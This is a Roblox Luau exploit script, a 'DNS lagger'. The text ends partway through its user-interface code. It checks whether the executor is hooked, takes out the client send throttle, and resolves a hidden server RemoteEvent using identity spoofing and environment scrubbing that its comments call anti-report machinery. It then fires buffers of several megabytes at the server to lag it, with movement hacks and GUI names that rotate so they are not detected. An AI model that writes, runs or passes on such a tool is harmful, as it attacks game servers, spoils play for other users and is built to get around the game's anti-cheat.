-- resselmy dns lagger
local Players           = game:GetService("Players")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")

-- ============================================================
-- INTEGRITY GATE  (silent bail if the environment looks hooked)
-- Only an AFFIRMATIVE hook detection stops the load; a detection
-- primitive the executor does not expose is treated as "can't
-- tell" and allowed, so a clean executor is never bricked.
-- ============================================================
local function integrityCheck()
	local isfh = isfunctionhooked
	if type(isfh) ~= "function" and type(syn) == "table" then isfh = syn.isfunctionhooked end
	local isCC = iscclosure

	-- security-sensitive functions this tool leans on
	local watched = {}
	local function add(fn) if type(fn) == "function" then watched[#watched + 1] = fn end end
	add(loadstring)
	add(Instance.new)
	add(game.GetService)
	add(game.FindFirstChild)
	local okRe, re = pcall(Instance.new, "RemoteEvent")
	if okRe and typeof(re) == "Instance" then
		add(re.FireServer)
		pcall(function() re:Destroy() end)
	end

	-- 1) purpose-built probe: blocks only when it reports an explicit hook
	if type(isfh) == "function" then
		for _, fn in ipairs(watched) do
			local ok, hooked = pcall(isfh, fn)
			if ok and hooked == true then return false end
		end
	end

	-- 2) core Roblox natives must stay C closures; a Lua-closure stand-in is a hook.
	--    loadstring is intentionally excluded (some executors implement it in Lua).
	if type(isCC) == "function" then
		local natives = { Instance.new, game.GetService, game.FindFirstChild }
		local okRe2, re2 = pcall(Instance.new, "RemoteEvent")
		if okRe2 and typeof(re2) == "Instance" then
			natives[#natives + 1] = re2.FireServer
			pcall(function() re2:Destroy() end)
		end
		for _, fn in ipairs(natives) do
			if type(fn) == "function" then
				local ok, isC = pcall(isCC, fn)
				if ok and isC == false then return false end
			end
		end
	end

	-- 3) __namecall hook — the usual FireServer interceptor. A Lua-closure namecall
	--    on the real game metatable is treated as tampering.
	if type(getrawmetatable) == "function" and type(isCC) == "function" then
		local okMt, mt = pcall(getrawmetatable, game)
		if okMt and type(mt) == "table" then
			local nc = rawget(mt, "__namecall")
			if type(nc) == "function" then
				local okC, isC = pcall(isCC, nc)
				if okC and isC == false then return false end
			end
		end
	end

	return true
end
if not integrityCheck() then return end

-- random instance-name generator (gui root + the name rotator below)
local function randName()
	local alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	local t = {}
	for i = 1, 12 do
		local k = math.random(1, #alpha)
		t[i] = string.sub(alpha, k, k)
	end
	return table.concat(t)
end

local LocalPlayer = Players.LocalPlayer
local playerGui   = LocalPlayer:WaitForChild("PlayerGui")

-- executor-dependent protected gui parent; falls back to PlayerGui
local function hostGui()
	local ok, h = pcall(function() return gethui() end)
	if ok and typeof(h) == "Instance" then return h end
	return playerGui
end

-- remove a previous instance if the script is re-run. the gui name is rotated every
-- 0.05s (below) so a stale copy can't be matched by name — track it in the exec env.
local ENV = (type(getgenv) == "function") and getgenv() or _G
do
	local prev = ENV.__resselmy_gui
	if typeof(prev) == "Instance" then pcall(function() prev:Destroy() end) end
end

-- lift the client send throttle (best-effort)
pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

-- ============================================================
-- PAYLOAD ENGINE
-- raw Luau buffer fired as a single RemoteEvent argument.
-- power = buffer bytes, delay = seconds between cycles.
-- ============================================================
local Engine = {}
Engine.running   = false
Engine.thread    = nil
Engine.remote    = nil
Engine.fires     = 0
Engine.lastError = nil
Engine.power     = 4200000    -- buffer bytes (default; set per version by applyActive)
Engine.delay     = 0.185      -- seconds between cycles (set by version)
Engine.custom    = 0.185      -- base delay seconds (persisted)
Engine.customPower = 4200000  -- base payload bytes (persisted)
Engine.carryDelay  = 0.09     -- carry-set delay seconds (persisted)
Engine.carryPower  = 3150000  -- carry-set payload bytes (persisted)
Engine.method    = 2          -- fixed to method 2 (getRemote resolver)
Engine.autoCarry = false      -- AUTO SWITCH ON CARRY: on/off (persisted)
Engine.carry     = false      -- live: currently on the carry set
Engine.streamer  = false      -- STREAMER MODE on/off (persisted)
Engine.cframeWalk= false      -- CFRAME WALK on/off (persisted)
Engine.cache     = nil
Engine.cacheKey  = nil

-- no presets: delay + payload size are typed directly (the base set). an optional carry set
-- is used while "Stealing". lower delay = more lag; power = buffer size in bytes.
local DELAY_MIN, DELAY_MAX = 0.01, 10
local POWER_MIN, POWER_MAX = 100000, 50000000

-- [remote plain-name c6425381-a7ec-4433-aaf9-4992e641a82c | source: operator getRemote() paste
--  2026-12-08 | returns the per-server hashed instance | UNVERIFIED live — cannot run the game here]
-- hashed-name resolver. the plain NAME below is what the client source writes; the server-specific
-- hash is what comes back. the long body is anti-report machinery (clean env + clean thread +
-- non-empty memory category) so the game's hashName does not flag an executor stack.
local function getRemote()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"  -- the plain name, as the game writes it
	local KIND = "auto"           -- "auto", or RemoteEvent / RemoteFunction / UnreliableRemoteEvent
	local IDENTITY = 8            -- 2 loses the Plugin capability; 8 is where executors run
	local MEMORY_CATEGORY = "Packages.Net"
	local TIMEOUT = 13

	local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }

	-- reuse across calls without a file-scope local, so the function stays self-contained
	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/" .. KIND
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end

	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity

	--- the clean environment -----------------------------------------------------------------

	-- names an env check might sniff for; stripped only when a filtered copy is needed
	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
		"setclipboard", "writefile", "readfile", "listfiles", "loadstring", "decompile",
		"saveinstance", "gethui", "identifyexecutor", "syn",
	}

	-- getrenv() hands back a table whose contents sit behind a metatable on most executors, so
	-- pairs() sees almost nothing. Globals have to be pulled by name, since indexing follows
	-- __index. Copying with pairs alone yields an empty env, and setfenv'ing that onto a frame
	-- makes even pcall nil.
	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}

	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function()
				return env[key]
			end)
			if ok and value ~= nil then
				table.insert(found, key)
			end
		end
		return found
	end

	local cleanEnv
	do
		local renv
		if getrenv then
			local ok, env = pcall(getrenv)
			if ok and type(env) == "table" then
				renv = env
			end
		end

		-- Prefer the real env untouched: it is the environment the module's own functions run
		-- in, so by definition the scan finds nothing objectionable in it.
		if renv and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = renv or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function()
				for key, value in pairs(source) do
					env[key] = value
				end
			end)
			for _, key in ipairs(STANDARD) do
				if env[key] == nil then
					local ok, value = pcall(function()
						return source[key]
					end)
					if ok then
						env[key] = value
					end
				end
			end
			for _, key in ipairs(BLOCK) do
				env[key] = nil
			end
			-- Set directly, never inherited: the module flags an env that has script, _G and
			-- shared only through a metatable, which is what a proxy table looks like.
			env._G = env
			env.shared = {}
			env.script = nil

			for _, key in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
				if env[key] == nil then
					env = nil  -- unusable; better to refuse than to run with a crippled env
					break
				end
			end
			cleanEnv = env
		end
	end

	if not cleanEnv then
		return nil, "no usable clean environment, so the call would be reported"
	end

	local function scrub(fn)
		if setfenv then
			pcall(setfenv, fn, cleanEnv)
		end
		return fn
	end

	--- the worker thread ---------------------------------------------------------------------

	-- fn must already be scrubbed by whoever made it. A closure handed in unscrubbed sits on
	-- the stack carrying your script's environment, and is exactly what gets caught.
	local function onCleanThread(fn)
		local out, failure, finished

		local callerIdentity
		if getIdentity then
			local ok, value = pcall(getIdentity)
			if ok and type(value) == "number" then
				callerIdentity = value
			end
		end
		local function restore()
			-- Some executors apply an identity change beyond the coroutine that made it, so
			-- the caller returns degraded and its next Instance write throws.
			if setIdentity and callerIdentity then
				pcall(setIdentity, callerIdentity)
			end
		end

		local body = function()
			if setIdentity then
				pcall(setIdentity, IDENTITY)
			end
			if setfenv then
				pcall(setfenv, 0, cleanEnv)   -- the one that matters; see the header
			end
			if debug and debug.setmemorycategory then
				pcall(debug.setmemorycategory, MEMORY_CATEGORY)
			end
			local ok, result = pcall(fn)
			if ok then
				out = result
			else
				failure = result
			end
			finished = true
		end
		scrub(body)

		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then
			return nil, tostring(err)
		end

		local waited = 0
		while not finished and waited < TIMEOUT do
			task.wait(0.05)
			waited += 0.05
			restore()
		end
		restore()

		if not finished then
			return nil, "no answer after " .. TIMEOUT .. "s"
		end
		return out, failure
	end

	--- the module ----------------------------------------------------------------------------

	local function looksLikeNet(value)
		if type(value) ~= "table" then
			return false
		end
		local ok, result = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and result == true
	end

	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then
					Net = obj
					break
				end
			end
		end
	end
	if not Net then
		-- Requiring it again can hit the module's own EventServiceLTM guard, which returns a
		-- stub whose getters do nothing, so the live table is always preferred above.
		local packages = game:GetService("ReplicatedStorage"):FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then
			return nil, "ReplicatedStorage.Packages.Net is not here"
		end
		local require1 = function()
			return require(module)
		end
		scrub(require1)
		local result = onCleanThread(require1)
		if not looksLikeNet(result) then
			return nil, "could not get a working Net table"
		end
		Net = result
	end

	--- ask it to hash -------------------------------------------------------------------------

	-- The getter waits on the hashed child, so a wrong kind costs the module's own 10s
	-- WaitForChild and tells us nothing. "auto" just tries them in order of how common they
	-- are; set KIND above to skip straight to one.
	local kinds = {}
	if KIND == "auto" then
		kinds = ORDER
	else
		kinds = { KIND }
	end

	local reasons = {}
	for _, kind in ipairs(kinds) do
		local getter = rawget(Net, kind)
		if type(getter) ~= "function" then
			table.insert(reasons, kind .. ": no such getter")
		else
			local call = function()
				return getter(Net, NAME)
			end
			scrub(call)   -- the frame that gets you caught if you forget it

			local remote, failure = onCleanThread(call)
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function()
					full = remote.Name
				end)

				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function()
							store.__getRemoteCache = cache
						end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end

				return full, remote
			end
			table.insert(reasons, kind .. ": " .. tostring(failure))
		end
	end

	-- Nothing resolved. A tripped env check looks exactly like this: the module returns a decoy
	-- hash and then waits forever on a child that will never exist.
	return nil, "no remote named " .. NAME .. " -- " .. table.concat(reasons, " | ")
end

if getgenv then
	getgenv().getRemote = getRemote
end

-- resolve the live remote instance. method 1 = legacy positional child,
-- method 2 = getRemote() hashed-name resolver. chosen by the top-right REMOTE switch;
-- this is entirely separate from the delay VERSION selector.
local function resolveLegacy()
	local ok, r = pcall(function()
		return game.ReplicatedStorage.Packages.Net:GetChildren()[806]
	end)
	if ok and typeof(r) == "Instance" then return r end
	return nil
end
local function resolveHashed()
	local ok, _, remote = pcall(getRemote)
	if ok and typeof(remote) == "Instance" then return remote end
	return nil
end
local function resolveRemote()
	-- Child 806: Packages.Net:GetChildren()[806] (same remote as Unpatched_packet_f3), with the getRemote hashed resolver as fallback
	return resolveLegacy() or resolveHashed()
end

Engine.resolving = false
local function tryResolveAsync()
	if Engine.resolving then return end
	Engine.resolving = true
	task.spawn(function()
		local r = resolveRemote()
		if r then Engine.remote = r end
		Engine.resolving = false
	end)
end

-- the building block: buffer.create(bytes), with a string fallback
local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local n = Engine.power
	local key = tostring(n)
	if Engine.cache ~= nil and Engine.cacheKey == key then
		return Engine.cache
	end
	Engine.cache = buildBuffer(n)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Engine.remote then
		Engine.lastError = "no remote"
		return false
	end
	local payload = Engine.buildCurrent()
	if payload == nil then
		Engine.lastError = "no payload"
		return false
	end
	-- method 2: one FireServer call per cycle
	local shots = 1
	local ok, err = pcall(function()
		for _ = 1, shots do
			Engine.remote:FireServer(payload)
		end
	end)
	if ok then
		Engine.fires += shots
		Engine.lastError = nil
		return true
	else
		Engine.lastError = tostring(err)
		return false
	end
end

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then
					task.wait(Engine.delay)
				else
					RunService.Heartbeat:Wait()
				end
			else
				tryResolveAsync()
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then
		pcall(task.cancel, Engine.thread)
	end
	Engine.thread = nil
end

-- ============================================================
-- UI  (FIBER components · CFrame walk)
-- ============================================================

-- resselmy dns — control panel UI (mock shell, inert lagger Engine)
--
-- Layout: 280-wide card, sections in order (ACTIVATE KEYBIND · UI SCALE ·
-- AUTO SWITCH ON CARRY · AUTOMATION · POWER/DELAY · ACTIVATE), drag, keybind,
-- auto-carry, streamer mask and persistence. Components revamped to the FIBER
-- (EXAMPLEUI) system: dark monochrome palette, white = on, green = live,
-- red = fault, spring-driven motion, flat switch rows, field wells, no gloss.
--
-- Live behaviour gated by its own switch:
--   CFrame walk — steps 7 studs / 0.1s along MOVE direction, only while you are
--                 actually moving AND the lagger (DNS) is active.

local Players          = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService       = game:GetService("RunService")
local HttpService      = game:GetService("HttpService")
local Workspace        = game:GetService("Workspace")
local CoreGuiService   = game:GetService("CoreGui")

local LocalPlayer = Players.LocalPlayer
local playerGui   = LocalPlayer:WaitForChild("PlayerGui")

local function randName()
	local alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	local t = {}
	for i = 1, 12 do
		local k = math.random(1, #alpha)
		t[i] = string.sub(alpha, k, k)
	end
	return table.concat(t)
end

local function hostGui()
	local ok, h = pcall(function() return gethui() end)
	if ok and typeof(h) == "Instance" then return h end
	return playerGui
end

local ENV = (type(getgenv) == "function") and getgenv() or _G
do
	local prev = ENV.__resselmy_gui
	if typeof(prev) == "Instance" then pcall(function() prev:Destroy() end) end
end

----------------------------------------------------------------------
-- 1 · palette (FIBER L) + metrics (OG proportions)
----------------------------------------------------------------------

local L = {
	bg         = Color3.fromRGB(16, 16, 18),
	bg2        = Color3.fromRGB(24, 25, 28),
	bar        = Color3.fromRGB(12, 13, 16),
	card       = Color3.fromRGB(15, 16, 19),
	cardStroke = Color3.fromRGB(150, 28, 38),
	ctrl       = Color3.fromRGB(42, 24, 28),
	ctrlHi     = Color3.fromRGB(70, 32, 38),
	field      = Color3.fromRGB(24, 12, 15),
	fieldStroke= Color3.fromRGB(120, 30, 40),
	hair       = Color3.fromRGB(96, 30, 38),
	track      = Color3.fromRGB(70, 34, 40),
	on         = Color3.fromRGB(238, 239, 242),
	accent     = Color3.fromRGB(255, 52, 64),
	accentDeep = Color3.fromRGB(170, 20, 32),
	knobOff    = Color3.fromRGB(170, 172, 180),
	knobOn     = Color3.fromRGB(26, 27, 32),
	text       = Color3.fromRGB(242, 242, 246),
	textDim    = Color3.fromRGB(214, 168, 172),
	textMuted  = Color3.fromRGB(150, 152, 160),
	off        = Color3.fromRGB(70, 70, 76),
	good       = Color3.fromRGB(80, 210, 120),
	goodDeep   = Color3.fromRGB(56, 170, 92),
	bad        = Color3.fromRGB(235, 70, 70),
	badDeep    = Color3.fromRGB(176, 46, 46),
	warn       = Color3.fromRGB(240, 190, 90),
	info       = Color3.fromRGB(120, 170, 250),
	white      = Color3.new(1, 1, 1),
	black      = Color3.new(0, 0, 0),
}

local CARD_W   = 280
local PADDING  = 18
local HEADER_H = 70
local MINI_W   = 300
local MINI_H   = 156
local GAP      = 12
local SEC_H    = 14
local ROW_H    = 36
local TOGGLE_H = 48
local SW_W, SW_H = 36, 20
local KNOB_D   = SW_H - 4
local R_CARD, R_CTRL, R_FIELD = 16, 10, 8
local R_FULL   = UDim.new(1, 0)

----------------------------------------------------------------------
-- 2 · fonts
----------------------------------------------------------------------

local FONT = {}
do
	local function build(families, weight, enumFallback)
		for _, fam in ipairs(families) do
			local ok, f = pcall(function()
				return Font.new("rbxasset://fonts/families/" .. fam .. ".json", weight, Enum.FontStyle.Normal)
			end)
			if ok and typeof(f) == "Font" then return { face = f, enum = enumFallback } end
		end
		return { face = nil, enum = enumFallback }
	end
	FONT.display = build({ "Oswald" },      Enum.FontWeight.SemiBold, Enum.Font.GothamBlack)
	FONT.med     = build({ "BuilderSans" }, Enum.FontWeight.Medium,   Enum.Font.Gotham)
	FONT.bold    = build({ "BuilderSans" }, Enum.FontWeight.SemiBold, Enum.Font.GothamBold)
	FONT.heavy   = build({ "BuilderSans" }, Enum.FontWeight.Bold,     Enum.Font.GothamBlack)
	FONT.num     = build({ "RobotoMono" },  Enum.FontWeight.Medium,   Enum.Font.Code)
	FONT.numBold = build({ "RobotoMono" },  Enum.FontWeight.Bold,     Enum.Font.Code)
end

----------------------------------------------------------------------
-- 3 · make + spring engine
----------------------------------------------------------------------

local function applyFont(o, spec)
	if spec.face then
		if pcall(function() o.FontFace = spec.face end) then return end
	end
	pcall(function() o.Font = spec.enum end)
end

local function make(class, props)
	local o = Instance.new(class)
	if o:IsA("GuiObject") then o.BorderSizePixel = 0 end
	if o:IsA("TextButton") then o.AutoButtonColor = false end
	local parent, font = nil, nil
	for k, v in pairs(props) do
		if k == "Parent" then parent = v
		elseif k == "_font" then font = v
		else o[k] = v end
	end
	if font then applyFont(o, font) end
	if parent then o.Parent = parent end
	return o
end

local spring, cancelSpring
do
	local PRE = { snappy = { 32, 0.86 }, gentle = { 17, 1.0 }, bouncy = { 26, 0.42 } }
	local live = setmetatable({}, { __mode = "k" })
	local function pack(v)
		local t = typeof(v)
		if t == "number" then return { v }, t end
		if t == "UDim2" then return { v.X.Scale, v.X.Offset, v.Y.Scale, v.Y.Offset }, t end
		if t == "Color3" then return { v.R, v.G, v.B }, t end
		if t == "Vector2" then return { v.X, v.Y }, t end
		return nil, t
	end
	local function build(x, t)
		if t == "number" then return x[1] end
		if t == "UDim2" then return UDim2.new(x[1], x[2], x[3], x[4]) end
		if t == "Color3" then return Color3.new(math.clamp(x[1], 0, 1), math.clamp(x[2], 0, 1), math.clamp(x[3], 0, 1)) end
		return Vector2.new(x[1], x[2])
	end
	local function tol(t, k)
		if t == "Vector2" or (t == "UDim2" and (k == 2 or k == 4)) then return 0.08 end
		return 0.0006
	end
	RunService.Heartbeat:Connect(function(dt)
		if next(live) == nil then return end
		dt = math.min(dt, 0.05)
		local n = math.max(1, math.ceil(dt * 240))
		local h = dt / n
		for inst, props in pairs(live) do
			if not inst.Parent then live[inst] = nil continue end
			for prop, st in pairs(props) do
				local x, v, g, w, z = st.x, st.v, st.g, st.w, st.z
				for _ = 1, n do
					for k = 1, #x do
						v[k] += (-w * w * (x[k] - g[k]) - 2 * z * w * v[k]) * h
						x[k] += v[k] * h
					end
				end
				local done = true
				for k = 1, #x do
					local tl = tol(st.t, k)
					if math.abs(x[k] - g[k]) > tl or math.abs(v[k]) > tl * 12 then done = false break end
				end
				if done then for k = 1, #x do x[k] = g[k] end props[prop] = nil end
				pcall(function() inst[prop] = build(x, st.t) end)
			end
			if next(props) == nil then live[inst] = nil end
		end
	end)
	function spring(inst, preset, goals)
		if not inst then return end
		local pr = PRE[preset] or PRE.snappy
		local props = live[inst]
		if not props then props = {} live[inst] = props end
		for prop, goal in pairs(goals) do
			local g, t = pack(goal)
			if g then
				local st = props[prop]
				if not st or st.t ~= t then
					local cur = pack(inst[prop]) or table.clone(g)
					st = { x = cur, v = table.create(#g, 0), t = t }
					props[prop] = st
				end
				st.g, st.w, st.z = g, pr[1], pr[2]
			end
		end
	end
	function cancelSpring(inst) live[inst] = nil end
end

----------------------------------------------------------------------
-- 4 · primitives
----------------------------------------------------------------------

local function corner(parent, r)
	return make("UICorner", { CornerRadius = (typeof(r) == "UDim") and r or UDim.new(0, r or R_CTRL), Parent = parent })
end
local function stroke(parent, col, tr, th)
	return make("UIStroke", { Color = col, Transparency = tr or 0, Thickness = th or 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = parent })
end
local function strokeTo(st, col, tr, preset)
	local goals = { Color = col }
	if tr ~= nil then goals.Transparency = tr end
	if preset then spring(st, preset, goals)
	else cancelSpring(st) st.Color = col if tr ~= nil then st.Transparency = tr end end
end
local function grad(parent, c0, c1, rot)
	if parent:IsA("GuiObject") then parent.BackgroundColor3 = L.white end
	return make("UIGradient", { Color = (typeof(c0) == "ColorSequence") and c0 or ColorSequence.new(c0, c1 or c0), Rotation = rot or 90, Parent = parent })
end
local function scaleOf(parent, v) return make("UIScale", { Scale = v or 1, Parent = parent }) end

-- FIBER surface: subtle vertical gradient (lighter top) + hairline stroke.
local function surface(host, radius, c0, c1, strokeCol, strokeTr)
	corner(host, radius)
	grad(host, c0, c1 or c0, 90)
	return stroke(host, strokeCol or L.hair, strokeTr == nil and 0.35 or strokeTr, 1.2)
end

local function pressFeedback(btn, sc, opt)
	opt = opt or {}
	local touch = UserInputService.TouchEnabled and not UserInputService.MouseEnabled
	local up = touch and 1 or (opt.hover or 1.035)
	local down = opt.press or 0.94
	local hovered, held = false, false
	local function rest() return hovered and up or 1 end
	btn.MouseEnter:Connect(function() hovered = true if not held then spring(sc, "snappy", { Scale = rest() }) end end)
	btn.MouseLeave:Connect(function() hovered, held = false, false spring(sc, "snappy", { Scale = 1 }) end)
	btn.InputBegan:Connect(function(io)
		if io.UserInputType == Enum.UserInputType.MouseButton1 or io.UserInputType == Enum.UserInputType.Touch then held = true spring(sc, "snappy", { Scale = down }) end
	end)
	btn.InputEnded:Connect(function(io)
		if io.UserInputType == Enum.UserInputType.MouseButton1 or io.UserInputType == Enum.UserInputType.Touch then
			held = false if touch then hovered = false end spring(sc, opt.release or "bouncy", { Scale = rest() })
		end
	end)
end

local function mark(parent, kind, sz, color, z)
	local th = math.max(2, math.floor(sz / 9))
	local len = math.floor(sz * 0.5)
	local function bar(rot)
		corner(make("Frame", { BackgroundColor3 = color or L.text, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromOffset(len, th), Rotation = rot, Active = false, ZIndex = z or 2, Parent = parent }), R_FULL)
	end
	if kind == "minus" then bar(0) elseif kind == "plus" then bar(0) bar(90) else bar(45) bar(-45) end
end

----------------------------------------------------------------------
-- 5 · engine state
----------------------------------------------------------------------

-- Engine is the real payload engine defined in the backend above (start/stop fire the
-- lagger; power/delay/custom/carry* and resolving/lastError live there). cframeWalk
-- flag was added to it; the UI only reads and sets Engine fields.

local WALK_STUDS, WALK_CARRY_STUDS, WALK_DELAY = 7, 5, 0.1
local DELAY_MIN, DELAY_MAX = 0.01, 10
local POWER_MIN, POWER_MAX = 100000, 50000000

local keybinds  = { activate = Enum.KeyCode.RightShift }
local capturing = nil
local guiScale  = 1.0
local SAVE_PATH = "resselmy_dns_config.json"

local function keyFromName(name, fallback)
	local ok, kc = pcall(function() return Enum.KeyCode[name] end)
	if ok and typeof(kc) == "EnumItem" then return kc end
	return fallback
end
local function stealingNow() return LocalPlayer ~= nil and LocalPlayer:GetAttribute("Stealing") == true end
local function charParts()
	local ch = LocalPlayer and LocalPlayer.Character
	if not ch then return nil, nil end
	local root = ch:FindFirstChild("HumanoidRootPart") or ch:FindFirstChild("UpperTorso") or ch:FindFirstChild("Torso")
	return ch:FindFirstChildOfClass("Humanoid"), root
end

----------------------------------------------------------------------
-- 6 · screen gui + name rotation
----------------------------------------------------------------------

local screenGui = make("ScreenGui", { Name = randName(), ResetOnSpawn = false, ZIndexBehavior = Enum.ZIndexBehavior.Sibling, IgnoreGuiInset = true, DisplayOrder = 9999, Parent = hostGui() })
ENV.__resselmy_gui = screenGui
task.spawn(function()
	while screenGui and screenGui.Parent do
		pcall(function()
			screenGui.Name = randName()
			for _, d in ipairs(screenGui:GetDescendants()) do d.Name = randName() end
		end)
		task.wait(0.05)
	end
end)

----------------------------------------------------------------------
-- 7 · toasts (QoL feedback — FIBER card, good/warn/alarm/info)
----------------------------------------------------------------------

local TOAST_W, TOAST_H, TOAST_MAX = 250, 40, 3
local TOAST_DWELL, ALARM_DWELL = 2.2, 4.5
local TONE = { ok = L.good, warn = L.warn, alarm = L.bad, info = L.info }

local toastHost = make("Frame", { AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.new(0.5, 0, 0, 14), Size = UDim2.new(0, TOAST_W, 0, 160), BackgroundTransparency = 1, ZIndex = 400, Parent = screenGui })
make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, HorizontalAlignment = Enum.HorizontalAlignment.Center, Padding = UDim.new(0, 8), Parent = toastHost })
local toastScale = scaleOf(toastHost, guiScale)
local liveToasts, toastSeq = {}, 0

local function closeToast(entry)
	if entry.closing then return end
	entry.closing = true
	for i = #liveToasts, 1, -1 do if liveToasts[i] == entry then table.remove(liveToasts, i) end end
	spring(entry.frame, "snappy", { Size = UDim2.new(0, TOAST_W, 0, 0) })
	spring(entry.panel, "snappy", { BackgroundTransparency = 1 })
	spring(entry.inner, "snappy", { Position = UDim2.new(0, 0, 0, -6) })
	task.delay(0.22, function() if entry.frame and entry.frame.Parent then entry.frame:Destroy() end end)
end
local function closeByKey(key) for _, e in ipairs(table.clone(liveToasts)) do if e.key == key then closeToast(e) end end end

local function toast(tone, glyph, text, opts)
	opts = opts or {}
	local col = TONE[tone] or L.info
	if opts.key then
		for _, e in ipairs(liveToasts) do
			if e.key == opts.key and not e.closing then
				e.label.Text = text e.glyph.Text = glyph e.stamp = os.clock()
				e.glyph.TextColor3 = col e.cap.BackgroundColor3 = col e.border.Color = col
				return e
			end
		end
	end
	while #liveToasts >= TOAST_MAX do closeToast(liveToasts[#liveToasts]) end
	toastSeq += 1
	local frame = make("Frame", { Size = UDim2.new(0, TOAST_W, 0, TOAST_H), BackgroundTransparency = 1, LayoutOrder = -toastSeq, ZIndex = 410, Parent = toastHost })
	local panel = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = L.card, BackgroundTransparency = 0.02, ClipsDescendants = true, ZIndex = 411, Parent = frame })
	corner(panel, 10)
	grad(panel, L.bg2, L.card, 90)
	local border = stroke(panel, col, 0.15, 1.2)
	local cap = make("Frame", { Size = UDim2.new(0, 4, 1, 0), BackgroundColor3 = col, ZIndex = 413, Parent = panel })
	corner(cap, UDim.new(0, 2))
	local inner = make("Frame", { Size = UDim2.fromScale(1, 1), Position = UDim2.new(0, 0, 0, -10), BackgroundTransparency = 1, ZIndex = 414, Parent = panel })
	local glyphLbl = make("TextLabel", { Position = UDim2.new(0, 14, 0, 0), Size = UDim2.new(0, 18, 1, 0), BackgroundTransparency = 1, Text = glyph, TextColor3 = col, TextSize = 16, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 415, Parent = inner, _font = FONT.heavy })
	local textLbl = make("TextLabel", { Position = UDim2.new(0, 38, 0, 0), Size = UDim2.new(1, -48, 1, 0), BackgroundTransparency = 1, Text = text, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 415, Parent = inner, _font = FONT.bold })
	local hit = make("TextButton", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 416, Parent = panel })
	local entry = { frame = frame, panel = panel, inner = inner, glyph = glyphLbl, label = textLbl, border = border, cap = cap, key = opts.key, stamp = os.clock(), closing = false, dwell = opts.dwell }
	if entry.dwell == nil then entry.dwell = (tone == "alarm") and ALARM_DWELL or TOAST_DWELL end
	table.insert(liveToasts, 1, entry)
	hit.MouseButton1Click:Connect(function() closeToast(entry) end)
	spring(inner, "bouncy", { Position = UDim2.new(0, 0, 0, 0) })
	return entry
end
task.spawn(function()
	while screenGui and screenGui.Parent do
		local now = os.clock()
		for i = #liveToasts, 1, -1 do
			local e = liveToasts[i]
			if e.dwell and not e.closing and (now - e.stamp) >= e.dwell then closeToast(e) end
		end
		task.wait(0.1)
	end
end)

----------------------------------------------------------------------
-- 8 · card (OG slab, FIBER surface, no gloss)
